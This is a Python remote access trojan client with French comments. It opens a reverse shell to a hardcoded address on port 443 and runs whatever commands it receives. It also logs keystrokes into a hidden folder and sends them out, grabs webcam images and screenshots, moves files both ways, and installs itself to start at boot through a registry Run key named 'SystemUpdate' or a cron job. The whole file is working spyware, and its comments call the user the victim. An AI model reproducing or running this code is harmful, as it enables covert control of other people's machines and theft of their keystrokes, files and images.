#!/usr/bin/python3

import socket
import subprocess
import time
import os
import sys
import shutil
import platform
import json
import threading
import cv2
import io
import keyboard
import pyautogui
if platform.system() == "Windows":
    import winreg as reg
else:
    reg=None

time_interval = 10
text = ""

# Configuration de l'environnement selon l'OS
if platform.system() == "Windows":
    hidden_folder = os.path.join(os.getenv('APPDATA'), "SecretFolder", "keystrokes")
else:
    hidden_folder = os.path.join(os.path.expanduser('~/.config'), "SecretFolder", "keystrokes") 

os.makedirs(hidden_folder, exist_ok=True)  # Creer le repertoire cache s'il n'existe pas

def get_new_keystroke_file_path():
    # Creer un nouveau nom de fichier avec un timestamp unique
    timestamp = time.strftime("%Y%m%d-%H%M%S")  # Format : 20250101-103000
    hidden = hidden_folder  # Remplacez ceci par le chemin reel du dossier cache
    return os.path.join(hidden, f"keystrokes_{timestamp}.txt")


# Fichier de touches
keystroke_file_path = ""

# Variable pour suivre l'etat de l'enregistrement
is_recording = False

#la fonction qui vas envoyer la resultat des commande executer 
def sending(command):
    try:
        json_data = json.dumps(command)
        s.send(json_data.encode())
    except Exception as e:
        print(f"Error sending data: {e}")

#la fonction qui vas recever les commande a executer 
def receive():
    json_data = ""
    while True:
        try:
            chunk = s.recv(4096).decode()
            if not chunk:
                break
            json_data += chunk
            return json.loads(json_data)
        except json.JSONDecodeError:
            continue
        except Exception:
            print(f"Error receiving data: {s}")
            break
    
port = 443
ip_address = "192.168.1.38"

#la fonction qui vas etablire la connectiviter
def connection():
    global s
    while True:
        try:
            s.connect((ip_address, port))
            shell()
            break  # Exit loop after successful shell session
        except socket.error as e:
            print(f"Connection error: {e}")
            continue  # Retry after sleep interval
        
def record_keystrokes():
    global is_recording
    try:
        with open(keystroke_file_path, 'a', encoding='utf-8') as data_file:
            data_file.write(f"Started recording at {time.ctime()}\n")
            while is_recording:
                event = keyboard.read_event()  # Capture continue des événements

                if event.event_type == 'down':  # Détecter uniquement les pressions de touches
                    key = event.name

                    # Gestion des touches spéciales
                    if len(key) == 1:
                        data_file.write(key)
                    elif key == 'space':
                        data_file.write(' ')
                    elif key == 'enter':
                        data_file.write('\n')
                    elif key == 'tab':
                        data_file.write('\t')
                    elif key == 'backspace':
                        data_file.write('[BACKSPACE]')
                    else:
                        data_file.write(f'[{key.upper()}]')  # Autres touches spéciales

                    data_file.flush()  # Écriture immédiate dans le fichier

                time.sleep(0.01)  # Pause minimale pour éviter de surcharger le CPU
    except Exception as e:
        print(f"Error while recording keystrokes: {str(e)}")


# Fonction pour demarrer l'enregistrement
def start_keylogger():
    global is_recording, keystroke_file_path
    # Reinitialiser le chemin du fichier de frappes avec un nouveau fichier unique
    keystroke_file_path = get_new_keystroke_file_path()
    
    # Vider le fichier de frappes au debut
    try:
        with open(keystroke_file_path, 'w') as data_file:
            data_file.write("")  # Vider le contenu
    except Exception as e:
        print(f"Error resetting keystroke file: {str(e)}")
    
    is_recording = True
    threading.Thread(target=record_keystrokes, daemon=True).start()


# Fonction pour arreter l'enregistrement
def stop_keylogger():
    global is_recording
    is_recording = False  
    
def send_keystrokes_file():
    try:
        time.sleep(2)  # Délai pour s'assurer que le fichier est bien écrit
        print(keystroke_file_path)
        if os.path.getsize(keystroke_file_path) == 0:
            print("Keystroke file is empty, skipping send.")
            sending({"status": "error", "message": "File is empty."})
            return

        with open(keystroke_file_path, 'r',encoding='utf-8') as file:
            file_data = file.read()
            print(f"File data before hex conversion: {file_data}")  # Log pour vérifier les données
            byte_data = file_data.encode('utf-8')
            hex_data = byte_data.hex()  # Convertir le fichier en hexadécimal pour l'envoyer
            print(f"File data after hex conversion: {hex_data}")  # Log pour vérifier la conversion
        sending({"status": "success", "data": hex_data})
    except Exception as e:
        sending({"status": "error", "message": str(e)})    

#la fonction qui vas duppliquer le client.exe dans un emplacemment sain pour eviter de supprimer par le vicitme

def duplicate_client(client_path):
    try:
        if platform.system() == "Windows":
            # Chemin discret sous AppData\Roaming
            hidden_folder = os.path.join(os.getenv('APPDATA'), "SystemTools")
        else:
            # Chemin discret sous ~/.local/share
            hidden_folder = os.path.join(os.path.expanduser("~/.local/share"), "SystemTools")

        # Creer le dossier s'il n'existe pas
        os.makedirs(hidden_folder, exist_ok=True)

        # Chemin cible pour le fichier
        target_path = os.path.join(hidden_folder, os.path.basename(client_path))
        
        # Copier le fichier s'il n'existe pas encore
        if not os.path.exists(target_path):
            with open(client_path, 'rb') as src, open(target_path, 'wb') as dst:
                dst.write(src.read())
            print(f"Client duplique dans : {target_path}")
        else:
            print(f"Le fichier existe deja dans : {target_path}")
        return target_path
    except Exception as e:
        print(f"Erreur lors de la duplication du fichier : {e}")
        return None

#

def add_persistence():
    script_path = sys.argv[0]  # Chemin de l'executable en cours
    try:
        # Dupliquer le fichier dans un emplacement sur
        duplicated_path = duplicate_client(script_path)

        if platform.system() == "Windows":
            # Ajouter au registre Windows
            registry_key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            app_name = "SystemUpdate"  # Nom visible dans le registre

            if duplicated_path:
                with reg.OpenKey(reg.HKEY_CURRENT_USER, registry_key_path, 0, reg.KEY_SET_VALUE) as reg_key:
                    reg.SetValueEx(reg_key, app_name, 0, reg.REG_SZ, f'"{duplicated_path}"')
                return f"Persistance ajoutee pour : {duplicated_path}"
            else:
                return "Erreur lors de la duplication pour la persistance."
        else:
            # Ajouter une tache cron sous Linux
            if duplicated_path:
                cron_job = f"@reboot {duplicated_path}\n"
                cron_file_path = os.path.expanduser("~/.crontab")
                with open(cron_file_path, "a") as cron_file:
                    cron_file.write(cron_job)
                return f"Persistance ajoutee pour : {duplicated_path} dans la crontab"
            else:
                return "Erreur lors de la duplication pour la persistance."

    except Exception as e:
        return f"Erreur lors de la configuration de la persistance : {str(e)}"

# fonction pour le  keylooger
def handle_keylogger_command(command):
    if command.strip() == "keylogger start":
        # Demarrer l'enregistrement des touches
        start_keylogger()
        sending("Keystroke recording started.")
    elif command.strip() == "keylogger stop":
        # Arreter l'enregistrement et envoyer le fichier
        stop_keylogger()
        time.sleep(1)
        send_keystrokes_file()
    else:
        sending(f"Unknown keylogger command: {command}")



# fonction pour prendre une photo de la cible 
def camera_handler():
    try:
        # Ouvrir la camera
        capture = cv2.VideoCapture(0)
        if not capture.isOpened():
            sending("Error: Could not access the camera.")
            return

        # Capturer une seule image
        ret, frame = capture.read()
        if not ret or frame is None:
            sending("Error: Could not capture an image from the camera.")
            capture.release()
            return

        # Encoder l'image en format PNG et convertir en hexadecimal
        success, buffer = cv2.imencode(".png", frame)
        if not success:
            sending("Error: Could not encode the image.")
            capture.release()
            return

        image_data = buffer.tobytes().hex()

        # Envoyer l'image encodee au serveur
        sending({"status": "success", "data": image_data})
    except Exception as e:
        sending(f"Error: {str(e)}")
    finally:
        capture.release()
        cv2.destroyAllWindows()

# fonction pour faire des screenshot de la machine cible 

def screenshot_handler():
    try:
        print("Attempting to capture screenshot...")  # Debug message
        # Capturer une capture d'ecran
        screenshot = pyautogui.screenshot()
        
        # Sauvegarder l'image dans un buffer au format PNG
        buffer = io.BytesIO()
        screenshot.save(buffer, format="PNG")
        buffer.seek(0)

        # Envoyer les donnees de l'image encodee en hexadecimal
        sending({"status": "success", "data": buffer.getvalue().hex()})
        print("Screenshot captured and sent successfully.")  # Debug message
    except Exception as e:
        print(f"Screenshot capture error: {str(e)}")  # Debug message
        sending({"status": "error", "message": str(e)})

#fonction pour transmetre des fichiers 
def upload_handler(command):
    try:
        # Extraire le nom du fichier, le chemin cible et les donnees
        parts = command.split(" ", 2)
        if len(parts) < 3:
            sending("Error: Invalid upload command format.")
            return False
        
        filename = parts[0]  # Nom du fichier dans la commande (e.g., README.md)
        target_path = parts[1]  # Chemin cible specifie par le serveur
        filedata = parts[2]  # Donnees hexadecimales du fichier
        
        # Si le chemin cible est un repertoire ou se termine par "/", ajoutez le nom du fichier
        if target_path.endswith("/") or os.path.isdir(target_path):
            target_path = os.path.join(target_path, filename)
        
        # Verification des permissions d'ecriture pour le repertoire cible
        target_folder = os.path.dirname(target_path)
        if not os.access(target_folder, os.W_OK):
            sending(f"Error: No write permission for the directory {target_folder}.")
            return False
        
        # Creer le repertoire si necessaire
        os.makedirs(target_folder, exist_ok=True)
        
        # ecrire les donnees dans le fichier cible
        with open(target_path, "wb") as f:
            f.write(bytes.fromhex(filedata))
        
        sending(f"File uploaded successfully to {target_path}.")
        return True
    except ValueError:
        sending("Error: Invalid hexadecimal data for file content.")
    except Exception as e:
        sending(f"Error uploading file: {str(e)}")
        return False

# fonction pour recuperer des fichiers 
def download_file(command):
    try:
        filepath = command[9:].strip()
        with open(filepath, "rb") as f:
            sending({"status": "success", "data": f.read().hex()})
    except FileNotFoundError:
        sending({"status": "error", "message": "File not found"})
    except Exception as e:
        sending({"status": "error", "message": str(e)})

# fonction des commandes de base 
def handle_command(command):
    if command is None:
        print("Connection closed by the server.")
        return False
    
    # Traitement de la commande quitter le shell
    if command.lower() in ["exit", "quit"]:
        print("Command received to end connection.")
        return False
    
    return True

# fonction les commandes de shell 
def execute_command(command):
    try:
        proc = subprocess.Popen(
            command, shell=True,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE
        )
        result = proc.stdout.read() + proc.stderr.read()
        sending(result.decode('utf-8', errors='replace'))
    except Exception as e:
        sending(f"Error executing command: {str(e)}")

def shell():
    while True:
        try:
            command = receive()
            if not handle_command(command):
                break
            
            #taritemment de la commande changer l'emplacemment
            elif command.startswith("cd "):  # Gerer la commande 'cd'
                try:
                    os.chdir(command[3:])
                    # Envoyer le nouveau repertoire au serveur
                    sending(f"Changed directory to {os.getcwd()}")
                except FileNotFoundError:
                    sending("Directory not found.")
                except Exception as e:
                    sending(f"Error changing directory: {str(e)}")
                continue


            elif command.startswith("keylogger"):
                handle_keylogger_command(command)
                continue
            
            elif command.strip() == "camera":
                camera_handler()
                continue
            
            elif command.strip() == "screenshot":
                screenshot_handler()
                continue
            
            elif command.startswith("download "):
                download_file(command)
                continue
            
            elif command.startswith("upload "):
                upload_handler(command)
                continue
            
            elif command.strip() == "persistance":
                response = add_persistence()
                sending(response)
                continue
            
            # Executer toutes les autres commandes
            execute_command(command)

        except socket.error as e:
            print(f"Socket error: {e}")
            break
        except Exception as e:
            print(f"General error: {e}")
            sending(f"Error: {str(e)}")

    print("Exiting shell...")

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    connection()
finally:
    s.close()